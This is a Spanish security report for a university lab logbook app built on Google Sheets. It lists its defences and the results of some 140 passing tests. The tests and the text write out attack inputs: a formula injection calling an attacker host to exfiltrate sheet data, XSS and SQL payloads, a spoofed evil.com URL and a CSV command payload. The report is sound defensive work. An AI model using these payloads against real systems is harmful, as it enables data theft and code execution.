# Seguridad de la bitácora A-004 (versión 7)

**Resultado:** 130 pruebas automáticas de seguridad y 13 de lectura de la credencial (código de barras y QR), todas correctas, más las 3 series de pruebas de funcionamiento (sin internet, sincronización, QR, recarga). El análisis estático del código terminó con 0 errores.

Las pruebas se corrieron contra un simulador de Google Sheets que ejecuta el mismo `Codigo.gs` que va en tu hoja. Tu hoja real y Netlify no se tocaron. Para repetirlas: `pruebas/correr_pruebas.sh` (instrucciones en `pruebas/LEEME.md`).

## Lo que cambió para blindarla

### 1. Ya no hay ninguna clave en la página

Antes, `config.js` llevaba la clave de Sheets y la huella del PIN. Como cualquiera puede abrir el código de una página web, cualquiera podía copiarlas.

Ahora **cada equipo tiene su propio código secreto**:

- se genera en la hoja con *Bitácora > Agregar equipo…*;
- se escribe una sola vez en ese equipo;
- la hoja solo guarda su huella SHA-256, no el código.

Sin un código válido, Apps Script **no entrega nada**: ni alumnos, ni registros, ni quién está dentro. Tampoco acepta registros. Si se pierde o roban un celular o una PC, *Bitácora > Desactivar equipo…* lo bloquea al instante.

Adivinar un código es impráctico. Tiene 24 dígitos hexadecimales (unos 92 bits), y el servidor solo deja hacer 30 intentos fallidos por minuto en total. A ese ritmo, tomaría más de 10²⁰ años.

### 2. El servidor no confía en la página

`Codigo.gs` revisa cada campo de cada registro, aunque la página ya lo haya revisado. Así, alguien que se salte la página y mande peticiones directas tampoco logra meter datos falsos.

| Campo | Regla |
|---|---|
| matrícula | letras, números y guiones, máximo 13 |
| nombre | solo letras, de 3 a 80 |
| tipo de registro | uno de la lista permitida |
| PC | con formato E01 a E99, o "Sin PC" |
| fecha | ni de días futuros ni de hace más de 90 días |
| correo | institucional (`uacm.edu.mx`) |

Además:

- Lo que no cumple se rechaza y no se escribe en la hoja.
- El nombre del equipo que aparece en `Registros` lo pone el servidor, así que nadie puede hacerse pasar por otro equipo.
- Hay un límite de 120 peticiones por minuto por equipo y un tope de tamaño por envío.
- `doGet` (abrir la URL en el navegador) solo dice "Bitácora activa". El diagnóstico ya no muestra matrículas ni nombres.

### 3. "Inyección SQL": aquí el riesgo real es otro

La bitácora no usa una base de datos SQL. Google Sheets no ejecuta SQL, así que un `' OR '1'='1` no tiene a qué atacar. Aun así se probó en todos los campos, y se rechaza.

El equivalente peligroso en una hoja de cálculo es la **inyección de fórmulas**. Por ejemplo, alguien registra como nombre `=IMPORTXML("http://sitio-del-atacante", ...)`. Si eso llegara a la hoja como fórmula, Sheets podría mandar datos de la hoja a otro sitio. La bitácora tiene tres defensas contra esto:

- La validación rechaza `=`, `+`, `@` y paréntesis en nombres, grupos y matrículas.
- Todo lo que se escribe en la hoja se guarda como texto. Si algo empieza con `=`, `+`, `-` o `@`, se le antepone un apóstrofo para que no pueda convertirse en fórmula.
- El CSV que exporta el vigilante hace lo mismo, para que Excel no ejecute nada al abrirlo.

### 4. La página no ejecuta nada que no sea suyo (XSS)

- Ningún dato se inserta como HTML. Se eliminó el último `innerHTML` y no hay `eval` ni `document.write`.
- La página tiene una **política de seguridad de contenido (CSP)** en `site/_headers` que Netlify aplica sola. Aunque un día apareciera un hueco, el navegador no ejecuta scripts inyectados, no convierte texto en código y **no puede enviar datos a ningún sitio que no sea Google Sheets**. Esto se comprobó: se insertaron manejadores `onerror`/`onclick` a propósito y el navegador los bloqueó.
- También tiene protección para que nadie meta la bitácora dentro de otra página (*clickjacking*).

### 5. Campos con límite

| Campos | Máximo de caracteres |
|---|---|
| matrícula (todos los campos) | 13 |
| nombre | 80 |
| grupo | 30 |
| correo | 100 |
| PIN | 8 |
| nombre del equipo | 40 |

Una persona no puede teclear ni pegar más de 13 caracteres en la matrícula.

El lector USB sí puede mandar el QR completo de la credencial. La app reconoce al lector porque teclea mucho más rápido que una persona (menos de 35 ms entre letras), y del QR solo conserva letras y números.

### 6. Robo de cuenta

- **PIN del vigilante:** se guarda con PBKDF2 (150 000 vueltas y sal aleatoria), nunca en texto. Tras 5 intentos fallidos se bloquea 5 minutos; si siguen fallando, el bloqueo se duplica hasta llegar a 1 hora. No se aceptan PIN obvios como 1111 o 1234.
- **No se puede alargar la sesión a mano:** cambiar el almacenamiento del navegador no abre el Modo vigilante.
- **Una credencial, una matrícula:** una credencial ya vinculada no se puede pasar a otra matrícula. Una matrícula que ya tiene credencial no acepta otra. Se revisa en la página y otra vez en el servidor.
- **Código de barras del frente:** solo se acepta si su contenido es una matrícula válida (letras, números y guiones, máximo 13). Un código de barras con cualquier otra cosa se rechaza. Funciona igual que escribir la matrícula, así que con `PERMITIR_CODIGO_BARRAS: false` se puede exigir el QR.
- **Opción nueva `VINCULAR_SOLO_VIGILANTE`** en `config.js`: con `true`, la primera vinculación de una credencial solo se puede hacer desde el Modo vigilante. Así nadie vincula su credencial a la matrícula de otro alumno.

### 7. Robo de información

- Un celular cualquiera que abre la página no descarga ningún alumno ni puede consultar matrículas.
- El código del equipo viaja solo dentro de la petición, nunca en la URL, así que no queda en historiales ni registros.
- La caché sin internet guarda solo los archivos de la página, ningún dato de Sheets.
- En la pantalla pública el mapa dice "ocupada", sin el nombre de quién está. Los nombres solo los ve el vigilante.

## Cómo blindar la hoja de Google

La URL de Apps Script es pública, pero **no da acceso a la hoja**. "Ejecutar como: Yo" significa que el script escribe en la hoja con tus permisos. "Quién tiene acceso: Cualquier usuario" solo permite *llamar* al script; no permite abrir la hoja. La página nunca necesita que compartas la hoja con nadie.

Lo que sí tienes que cuidar:

1. **Compartir > Acceso general = "Restringido".** Nunca "Cualquier persona con el enlace". En la hoja, el menú *Bitácora > Revisar quién tiene acceso a la hoja* lista a todos los que pueden verla o editarla.
2. **Pocos editores.** Quien puede editar la hoja también puede ver y cambiar el código de Apps Script y generar códigos de equipo. Si alguien solo debe consultar, dale permiso de **Lector**, no de Editor.
3. **Cuenta dedicada con verificación en 2 pasos.** Lo ideal es una cuenta del laboratorio, con contraseña larga y verificación en 2 pasos. Si esa cuenta cae, cae todo; es el punto más importante.
4. **No dejes esa cuenta abierta en la PC de la puerta.** Si Chrome de la puerta tiene la sesión de Google iniciada, cualquiera que se siente ahí puede abrir la hoja. La bitácora no necesita ninguna sesión de Google en los equipos.
5. **Protege la hoja `Registros`** (*Datos > Proteger hojas y rangos*, solo tú puedes editar). Así ni los editores de confianza pueden borrar o alterar la bitácora por error.
6. **Historial de versiones** (*Archivo > Historial de versiones*). Si algo se borra, ahí se recupera.
7. **Los códigos de equipo son como llaves.** No los pegues en una etiqueta en el equipo ni los mandes por chats grupales. Si sospechas que uno se filtró: *Desactivar equipo…* y crea otro.

## La PC de la puerta

- **Chrome en modo kiosko** (ya está en el LEEME).
- **Bloquea las herramientas de desarrollador** con una política de Chrome. Con ellas, alguien podría leer la lista de alumnos que el equipo guarda para funcionar sin internet, o copiar el código del equipo.
  - Windows (como administrador, en PowerShell):
    `$k = "HKLM:\SOFTWARE\Policies\Google\Chrome"; if (-not (Test-Path $k)) { New-Item -Path $k -Force | Out-Null }; New-ItemProperty -Path $k -Name DeveloperToolsAvailability -Value 2 -PropertyType DWord -Force`
  - Linux, Chrome: crea `/etc/opt/chrome/policies/managed/bitacora.json` con `{"DeveloperToolsAvailability": 2, "IncognitoModeAvailability": 1}`.
  - Linux, Chromium: el mismo archivo, en `/etc/chromium/policies/managed/`.
  - Comprueba en `chrome://policy` que aparezca.
- **Usuario sin permisos de administrador** en esa PC.
- **Modo vigilante:** en ese equipo, deja "Mantener abierto" en **5 minutos**.

## Riesgos que quedan

Ningún sistema sin servidor propio es invulnerable. Esto es lo que sigue siendo posible, y cómo reducirlo:

| Riesgo | Qué tan grave | Cómo reducirlo |
|---|---|---|
| Alguien con acceso físico a un equipo **ya configurado** y con herramientas de desarrollador abiertas copia el código del equipo o la lista de alumnos | Medio | Política de Chrome de arriba, kiosko, desactivar el equipo si se sospecha |
| Se compromete la cuenta de Google dueña de la hoja | Alto | Verificación en 2 pasos, cuenta dedicada, no usarla en equipos compartidos |
| Un editor de la hoja actúa de mala fe | Alto | Pocos editores, proteger `Registros`, historial de versiones |
| Un alumno teclea la matrícula de otro (si `PERMITIR_MATRICULA_TECLEADA` es `true`) | Bajo | Ponerlo en `false` cuando la mayoría tenga su credencial vinculada |
| Alguien imprime un código de barras con la matrícula de otro (si `PERMITIR_CODIGO_BARRAS` es `true`) | Bajo | El código de barras del frente solo trae la matrícula; para exigir el QR, ponerlo en `false` |
| Un alumno vincula su credencial a la matrícula de otro que aún no tiene (si `VINCULAR_SOLO_VIGILANTE` es `false`) | Bajo | Ponerlo en `true`, o revisar la hoja `Vinculos`; para corregir, se borra la fila |
| Copiar el QR de una credencial (por ejemplo, una foto) | Bajo | El QR de la UACM está cifrado y no se puede verificar sin conexión con la universidad; el vigilante ve el nombre en pantalla |
| Una avalancha de peticiones agota las cuotas gratuitas de Google por un rato | Bajo | No se pierden datos: cada equipo guarda todo y reintenta solo |
| Alguien borra los datos del navegador antes de que se sincronicen | Bajo | Sincronizar seguido y exportar CSV si hubo días sin internet |

## Cómo se probó

| Tipo | Qué se hizo | Resultado |
|---|---|---|
| Caja blanca del servidor | Se ejecutaron las funciones internas de `Codigo.gs` (validación y limpieza) con 53 entradas de ataque, incluidas cadenas de 100 000 caracteres para buscar expresiones regulares lentas (ReDoS) | 53 de 53 |
| Caja blanca de la página | Funciones internas (`validarMatricula`, `interpretar`) con entradas de ataque | 15 de 15 |
| Análisis estático | ESLint con `eslint-plugin-security` y `eslint-plugin-no-unsanitized` sobre la página y el Apps Script | 0 errores. Quedan 24 avisos genéricos de "acceso a objeto con variable"; se revisaron uno por uno: son índices numéricos del SHA-256 y del CSV, o mapas creados sin prototipo |
| Caja negra de la API | Peticiones directas: sin código, con código falso, en minúsculas, como objeto o con SQL; cuerpos que no son JSON, de 400 KB o con 201 registros; 10 registros maliciosos; suplantación de equipo; reenvíos duplicados; fuerza bruta; límite de peticiones | 18 de 18 |
| Caja negra de la interfaz, con la CSP activa | 12 cargas XSS, SQL o de fórmula en la matrícula; QR malicioso por lector USB; 9 formularios de registro maliciosos; URL y nombre de equipo maliciosos; CSV malicioso al importar y exportar; inyección directa en la página | 26 de 26 |
| Robo de cuenta | Revinculación de credenciales (página y servidor), fuerza bruta del PIN, manipulación del almacenamiento, equipo desactivado, `VINCULAR_SOLO_VIGILANTE` | 10 de 10 |
| Robo de información | Exfiltración bloqueada por la CSP, cabeceras, código fuera de la URL, caché, secretos en archivos públicos, celular sin código | 8 de 8 |
| Funcionamiento | Sin internet y sincronización, QR (incluso con lector de otra distribución de teclado), estatus de baja, recarga en Modo vigilante, mapa de 20 PCs | 3 series correctas |

## Anexo: detalle de cada prueba

### Validación de registros (37 de 37)

| Prueba | Resultado |
|---|---|
| Registro correcto se acepta | Pasó · aceptado |
| tipo desconocido (admin) | Pasó · rechazado (campo: tipo) |
| tipo con inyección | Pasó · rechazado (campo: tipo) |
| id que no es UUID | Pasó · rechazado (campo: id) |
| matrícula con SQL | Pasó · rechazado (campo: matrícula) |
| matrícula de 14 caracteres | Pasó · rechazado (campo: matrícula) |
| matrícula con espacios | Pasó · rechazado (campo: matrícula) |
| matrícula con <script> | Pasó · rechazado (campo: matrícula) |
| matrícula vacía | Pasó · rechazado (campo: matrícula) |
| nombre con <script> | Pasó · rechazado (campo: nombre) |
| nombre con fórmula =IMPORTXML | Pasó · rechazado (campo: nombre) |
| nombre con fórmula +HYPERLINK | Pasó · rechazado (campo: nombre) |
| nombre con @SUM | Pasó · rechazado (campo: nombre) |
| nombre con comillas y punto y coma | Pasó · rechazado (campo: nombre) |
| nombre de 81 caracteres | Pasó · rechazado (campo: nombre) |
| nombre con salto de línea | Pasó · rechazado (campo: nombre) |
| nombre con carácter de control | Pasó · rechazado (campo: nombre) |
| nombre con override de dirección (RLO) | Pasó · rechazado (campo: nombre) |
| estación inexistente (E999) | Pasó · rechazado (campo: estación) |
| estación con ruta ../ | Pasó · rechazado (campo: estación) |
| fecha con formato raro | Pasó · rechazado (campo: fecha) |
| hora (ts) inválida | Pasó · rechazado (campo: hora) |
| hora 10 días en el futuro | Pasó · rechazado (campo: hora fuera de rango) |
| hora de hace 1 año | Pasó · rechazado (campo: hora fuera de rango) |
| modo inventado (root) | Pasó · rechazado (campo: modo) |
| laboratorio con símbolos | Pasó · rechazado (campo: laboratorio) |
| vínculo sin huella válida | Pasó · rechazado (campo: credencial) |
| alta sin grupo | Pasó · rechazado (campo: grupo) |
| alta con grupo =fórmula | Pasó · rechazado (campo: grupo) |
| alta con correo externo | Pasó · rechazado (campo: correo) |
| alta con correo con dos @ | Pasó · rechazado (campo: correo) |
| alta con correo de dominio parecido | Pasó · rechazado (campo: correo) |
| alta con correo terminado en xuacm.edu.mx | Pasó · rechazado (campo: correo) |
| objeto con __proto__ | Pasó · rechazado (campo: ACEPTADO) |
| valor numérico en lugar de texto | Pasó · rechazado (campo: ACEPTADO) |
| arreglo en lugar de registro | Pasó · rechazado (campo: formato) |
| Correo institucional con subdominio se acepta | Pasó · ok |

### Anti-fórmulas al escribir en Sheets (8 de 8)

| Prueba | Resultado |
|---|---|
| "=1+1" → "'=1+1" | Pasó · '=1+1 |
| "+HYPERLINK(\"x\")" → "'+HYPERLINK(\"x\")" | Pasó · '+HYPERLINK("x") |
| "-Ana" → "'-Ana" | Pasó · '-Ana |
| "@SUM(A1)" → "'@SUM(A1)" | Pasó · '@SUM(A1) |
| "\t=1+1" → "'=1+1" | Pasó · '=1+1 |
| "Ana‮txt" → "Anatxt" | Pasó · Anatxt |
| "Ana\r\nPérez" → "AnaPérez" | Pasó · AnaPérez |
| "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxx" → "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxx" | Pasó · xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx |

### Limpieza al leer la hoja (7 de 7)

| Prueba | Resultado |
|---|---|
| matrícula con símbolos (<b>) se descarta, no se «arregla» | Pasó · (descartada) |
| matrícula con espacios se acepta sin ellos | Pasó · 180030123 |
| matrícula =1+1 se descarta | Pasó · (descartada) |
| matrícula de 20 caracteres se descarta | Pasó · (descartada) |
| nombre con HTML | Pasó · img srcx onerroralertAna |
| grupo con fórmula | Pasó · HYPERLINK1 |
| nombre de equipo con <script> | Pasó · (rechazado) |

### Resistencia a ReDoS (1 de 1)

| Prueba | Resultado |
|---|---|
| 600 validaciones con textos de 5,000 a 100,000 caracteres | Pasó · 5 ms |

### API (Apps Script) (18 de 18)

| Prueba | Resultado |
|---|---|
| GET con la clave vieja y accion=datos no entrega datos | Pasó · {'ok': True, 'mensaje': 'Bitácora activa'} |
| POST sin código de equipo es rechazado | Pasó · {'ok': False, 'error': 'equipo no autorizado'} |
| POST con código inventado es rechazado | Pasó · {'ok': False, 'error': 'equipo no autorizado'} |
| Código en minúsculas (formato distinto) es rechazado | Pasó · {'ok': False, 'error': 'equipo no autorizado'} |
| Código como objeto (inyección tipo NoSQL) es rechazado | Pasó · {'ok': False, 'error': 'equipo no autorizado'} |
| Código con inyección SQL es rechazado | Pasó · {'ok': False, 'error': 'equipo no autorizado'} |
| Cuerpo que no es JSON | Pasó · {'ok': False, 'error': 'petición inválida'} |
| Cuerpo que es un arreglo | Pasó · {'ok': False, 'error': 'petición inválida'} |
| Petición de 400 KB es rechazada por tamaño | Pasó · {'ok': False, 'error': 'petición demasiado grande'} |
| Acción inexistente | Pasó · {'ok': False, 'error': 'acción no válida'} |
| Más de 200 registros en un envío | Pasó · {'ok': False, 'error': 'demasiados registros en un envío'} |
| 10 registros maliciosos: todos rechazados y ninguno escrito | Pasó · rechazados=10 filas nuevas=0 motivos=['tipo', 'matrícula', 'matrícula', 'nombre', 'nomb… |
| El nombre del equipo lo pone el servidor (no se puede falsificar) | Pasó · Puerta PC |
| Reenviar el mismo registro 3 veces no lo duplica | Pasó · 1 fila(s) |
| El diagnóstico no incluye matrículas ni nombres | Pasó · ['alumnos_en_lista', 'faltan', 'hojas', 'hora', 'ok'] |
| Fuerza bruta: 40 códigos aleatorios, ninguno entra y el servidor frena tras 30 | Pasó · válidos=0, frenados=10 |
| Límite por equipo: más de 120 peticiones por minuto se frenan | Pasó · frenadas=5 de 125 |
| Entropía del código de equipo | Pasó · 24 dígitos hexadecimales ≈ 92 bits aleatorios: adivinarlo a 30 intentos/min tomaría más… |

### Robo de cuenta (10 de 10)

| Prueba | Resultado |
|---|---|
| Vincular una segunda credencial a la matrícula de otro alumno (servidor) | Pasó · [{'id': 'eddbcb62-5418-4e6e-a149-3e5a464609e7', 'motivo': 'la matrícula ya tiene otra c… |
| Reasignar la credencial de un alumno a otra matrícula (servidor) | Pasó · [{'id': '2411348c-df11-4490-a929-db6704b4fa33', 'motivo': 'credencial ya vinculada a ot… |
| Equipo robado: al desactivarlo en la hoja deja de funcionar al instante | Pasó · {'ok': False, 'error': 'equipo no autorizado'} |
| Fuerza bruta del PIN: tras 5 intentos se bloquea (ni el PIN correcto entra) | Pasó · Demasiados intentos. Espera 5 minuto(s). |
| El PIN no se guarda en texto ni con SHA-256 simple (PBKDF2 con sal, 150,000 vueltas) | Pasó · iteraciones=150000, sal=dd225765… |
| Alterar localStorage para alargar la sesión de vigilante no da acceso | Pasó · pide PIN |
| Alterar sessionStorage para abrir el panel del vigilante no da acceso | Pasó · regresa al inicio |
| Vincular mi credencial a la matrícula de otro alumno (interfaz) | Pasó · Esa matrícula ya tiene otra credencial vinculada. Pide al responsable que la cambie. |
| Con VINCULAR_SOLO_VIGILANTE: el alumno no puede vincular una credencial nueva por su cuenta | Pasó · Tu credencial todavía no está vinculada. Pide al vigilante que la vincule (solo se hace… |
| Equipo desactivado en la hoja: la app avisa «Equipo no autorizado» | Pasó · Equipo no autorizado |

### Caja blanca (funciones de la app) (15 de 15)

| Prueba | Resultado |
|---|---|
| validarMatricula('18-003-0123') = '18-003-0123' | Pasó · '18-003-0123' |
| validarMatricula(' 18 003 0123 ') = '180030123' | Pasó · '180030123' |
| validarMatricula('18-003-01234567') = '' | Pasó · '' |
| validarMatricula("1' OR '1'='1") = '' | Pasó · '' |
| validarMatricula('<script>') = '' | Pasó · '' |
| validarMatricula('=1+1') = '' | Pasó · '' |
| validarMatricula('18-003-0123\u202e') = '18-003-0123' | Pasó · '18-003-0123' |
| validarMatricula('') = '' | Pasó · '' |
| validarMatricula('----') = '' | Pasó · '' |
| interpretar('https://registroescolar.uacm.edu.mx/app?') → qr; el token solo conserva letras y números | Pasó · {"tipo": "qr", "token": "Zx9PruebaFalsa0Credencial1Qw3rtyUiop0AsdU"} |
| interpretar('datos=<img src=x onerror=alert(1)>') → qr; el token solo conserva letras y números | Pasó · {"tipo": "qr", "token": "imgsrcxonerroralert1"} |
| interpretar('18-003-0123') → matricula; el token solo conserva letras y números | Pasó · {"tipo": "matricula", "clave": "180030123", "texto": "18-003-0123"} |
| interpretar('javascript:alert(1)') → qr; el token solo conserva letras y números | Pasó · {"tipo": "qr", "token": "javascriptalert1"} |
| interpretar('<script>') → invalida; el token solo conserva letras y números | Pasó · {"tipo": "invalida"} |
| interpretar(texto de 500 caracteres) → se ignora | Pasó · null |

### Interfaz (XSS, inyección, límites) (26 de 26)

| Prueba | Resultado |
|---|---|
| Matrícula tecleada de 30 caracteres: el campo solo acepta 13 | Pasó · 13 caracteres: 1234567890123 |
| Matrícula pegada de 60 caracteres: se corta a 13 | Pasó · 13 caracteres |
| 12 cargas XSS / SQL / fórmula en el campo de matrícula | Pasó · __xss=None, diálogos=[] |
| Matrícula con inyección SQL: rechazada con mensaje claro | Pasó · La matrícula solo puede tener letras, números y guiones, con un máximo de 13 caracteres. |
| QR malicioso leído por lector USB: solo se usan letras y números | Pasó · pantalla de vinculación, sin ejecutar nada |
| Registro de alumno: nombre con <script> → rechazado | Pasó · Escribe tu nombre completo solo con letras (de 3 a 80). |
| Registro de alumno: nombre con =IMPORTXML → rechazado | Pasó · Escribe tu nombre completo solo con letras (de 3 a 80). |
| Registro de alumno: nombre con SQL → rechazado | Pasó · Escribe tu nombre completo solo con letras (de 3 a 80). |
| Registro de alumno: grupo con fórmula → rechazado | Pasó · Grupo o carrera no válido: letras, números, espacios, punto, guion o diagonal (máximo 30). |
| Registro de alumno: grupo con <img onerror> → rechazado | Pasó · Grupo o carrera no válido: letras, números, espacios, punto, guion o diagonal (máximo 30). |
| Registro de alumno: correo externo → rechazado | Pasó · El correo debe ser institucional (termina en uacm.edu.mx) o déjalo vacío. |
| Registro de alumno: correo con dominio parecido → rechazado | Pasó · El correo debe ser institucional (termina en uacm.edu.mx) o déjalo vacío. |
| Registro de alumno: matrícula con símbolos → rechazado | Pasó · Matrícula no válida: solo letras, números y guiones, máximo 13. |
| Registro de alumno: nombre de 2 letras → rechazado | Pasó · Escribe tu nombre completo solo con letras (de 3 a 80). |
| Registro sin aceptar el aviso de datos → no avanza | Pasó · bloqueado por el navegador (campo obligatorio) |
| Registro válido con acentos, apóstrofo y guion → aceptado | Pasó · aceptado |
| Todos los campos tienen longitud máxima | Pasó · alta-matricula:13, alta-nombre:80, alta-grupo:30, alta-correo:100, vin-matricula:13, ma… |
| URL de Sheets maliciosa rechazada: javascript:window.__xss=1 | Pasó · La URL debe empezar con https://script.google.com/macros/s/ y terminar en /exec. |
| URL de Sheets maliciosa rechazada: https://evil.com/macros/s/abc/exec | Pasó · La URL debe empezar con https://script.google.com/macros/s/ y terminar en /exec. |
| URL de Sheets maliciosa rechazada: https://script.google.com.evil.com/macros/s/A | Pasó · La URL debe empezar con https://script.google.com/macros/s/ y terminar en /exec. |
| URL de Sheets maliciosa rechazada: data:text/html,<script>1</script> | Pasó · La URL debe empezar con https://script.google.com/macros/s/ y terminar en /exec. |
| Nombre de equipo con HTML rechazado | Pasó · Nombre del equipo: de 2 a 40 letras, números, espacios, punto o guion. |
| CSV malicioso: se limpian nombres y se omiten matrículas inválidas | Pasó · Se importaron 3 alumnos de la lista oficial (2 fila(s) omitidas por matrícula inválida)… |
| CSV exportado neutraliza fórmulas (=, +, -, @) | Pasó · x1,entrada,1,'=cmd/' /C calc'!A0,,,'@SUM(1),autoregistro,A-004,si, |
| CSP: un manejador inyectado (onerror/onclick) no se ejecuta | Pasó · violaciones CSP registradas: 2 |
| CSP: la página no puede convertir texto en código (eval / setTimeout con texto) | Pasó · ['script-src:eval'] |

### Robo de información (8 de 8)

| Prueba | Resultado |
|---|---|
| CSP: la página no puede enviar datos a otros sitios (exfiltración) | Pasó · bloqueado |
| Cabeceras anti-clickjacking y anti-MIME | Pasó · X-Frame-Options=DENY, nosniff=nosniff |
| El código del equipo nunca viaja en la URL | Pasó · 174 peticiones revisadas |
| La app solo se comunica con su propio sitio y con Sheets | Pasó · ninguno externo |
| La caché sin internet guarda solo archivos de la app (ningún dato de Sheets) | Pasó · 13 archivos |
| Ningún archivo público contiene la clave, el PIN ni códigos de equipo | Pasó · config.js solo trae la URL |
| Un celular cualquiera que abre la página no descarga ningún alumno | Pasó · alumnos descargados: 0 |
| Tampoco puede consultar matrículas en Sheets | Pasó · va al formulario de registro, sin nombre del alumno |

### Código de barras y QR (13 de 13)

| Prueba | Resultado |
|---|---|
| Lector USB, código de barras con guiones (18-003-0123) | Pasó · Ana López Pérez |
| Lector USB, código de barras sin guiones (180030123) | Pasó · Ana López Pérez |
| Lector USB, código de barras Code 39 con asteriscos (*19-003-0456*) | Pasó · Bruno Díaz Mora |
| Lector USB, código de barras malicioso: rechazado | Pasó · rechazado |
| Lector USB, el QR sigue funcionando (pide vincular) | Pasó · pantalla de vinculación |
| Matrícula tecleada a mano con PERMITIR_MATRICULA_TECLEADA=false: rechazada | Pasó · Pasa tu credencial (código de barras o QR) por el lector o usa la cámara. |
| Código de barras con PERMITIR_MATRICULA_TECLEADA=false: aceptado | Pasó · Ana López Pérez |
| Código de barras con PERMITIR_CODIGO_BARRAS=false: rechazado | Pasó · Pasa tu credencial (código de barras o QR) por el lector o usa la cámara. |
| Android (BarcodeDetector): lee el código de barras con la cámara | Pasó · Ana López Pérez; formatos pedidos=['qr_code', 'code_128', 'code_39', 'ean_13']; ZXing c… |
| Android: no carga ZXing (usa el detector del navegador) | Pasó ·  |
| Cámara de PC (ZXing): lee el código de barras Code 128 | Pasó · Ana López Pérez en 0.2 s; BarcodeDetector=False; errores=[] |
| Cámara de PC (ZXing): lee el código de barras Code 39 | Pasó · Bruno Díaz Mora en 0.2 s; BarcodeDetector=False; errores=[] |
| Cámara de PC (jsQR): el QR de la credencial sigue funcionando | Pasó · pide vincular, en 0.1 s; errores=[] |
